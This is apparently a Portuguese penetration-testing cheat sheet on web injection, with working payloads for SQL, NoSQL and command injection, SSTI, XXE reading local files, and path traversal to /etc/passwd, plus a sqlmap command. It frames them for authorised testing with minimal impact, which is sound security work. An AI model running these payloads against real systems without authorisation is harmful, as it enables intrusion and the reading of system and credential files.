---
title: Injeção em aplicações web (SQLi, NoSQL, comando, SSTI, XXE, LFI)
tags: [sqli, nosql, ssti, xxe, lfi, rce, injection]
---

# Injeção web

Regra de ouro: prove a injeção com a menor alteração de estado possível.
Prefira `SELECT`/`UNION` a `DROP`/`UPDATE`/`DELETE`; prefira leitura de um
arquivo de teste a escrita; nunca exfiltre bases inteiras.

## 1. SQL Injection

Sinais: erro de sintaxe, mudança de status, diferença de conteúdo, tempo.

```bash
# booleano
' AND 1=1-- -     vs     ' AND 1=2-- -
# erro
'
# tempo (use com cautela, 1 execução)
' AND SLEEP(3)-- -
```

```bash
sqlmap -u "https://alvo/item?id=1" --batch --level=2 --risk=1 \
       --technique=BEU --dbs
```

- Confirme com duas respostas diferenciais (controle + teste).
- `--technique=BEU` evita stacked queries destrutivas.
- Para provar impacto, extraia apenas `current_database()`, `current_user()`
  ou uma linha de exemplo redigida.

## 2. NoSQL Injection

```json
{"usuario": {"$ne": null}, "senha": {"$ne": null}}
{"usuario": "admin", "senha": {"$regex": "^a"}}
```

Teste em JSON, query string (`usuario[$ne]=x`) e formulários urlencoded.

## 3. Command Injection

```text
; id
| id
$(id)
`id`
%0a id
```

Prefira `sleep 3` ou `ping -c 1 <callback>` para confirmar OOB, em vez de
executar comandos que alterem o sistema.

## 4. SSTI

```text
{{7*7}}        -> 49   (Jinja2/Twig)
${7*7}         -> 49   (Freemarker/JSP EL)
<%= 7*7 %>     -> 49   (ERB)
#{7*7}         -> 49   (Ruby)
```

Confirme o engine antes de tentar RCE. Para impacto, demonstre leitura de
variável de ambiente controlada (`{{7*'7'}}` e afins), não execução arbitrária.

## 5. XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]>
<r>&x;</r>
```

Para OOB use um DTD externo em domínio controlado (interactsh). XML em
uploads, SOAP, SAML e importadores é o alvo usual.

## 6. Path Traversal / LFI

```text
../../../../etc/passwd
..%2f..%2f..%2fetc%2fpasswd
....//....//....//etc/passwd
```

Teste também wrappers (`php://filter/convert.base64-encode/resource=index.php`)
e inclusão de arquivos enviados via upload.

## 7. Validação

- Sempre colete a resposta de controle (sem payload) e a de exploração.
- Um 500 isolado não é prova; confirme reprodutibilidade (2–3 execuções).
- Registre método, URL, payload, status, trecho do corpo e horário.
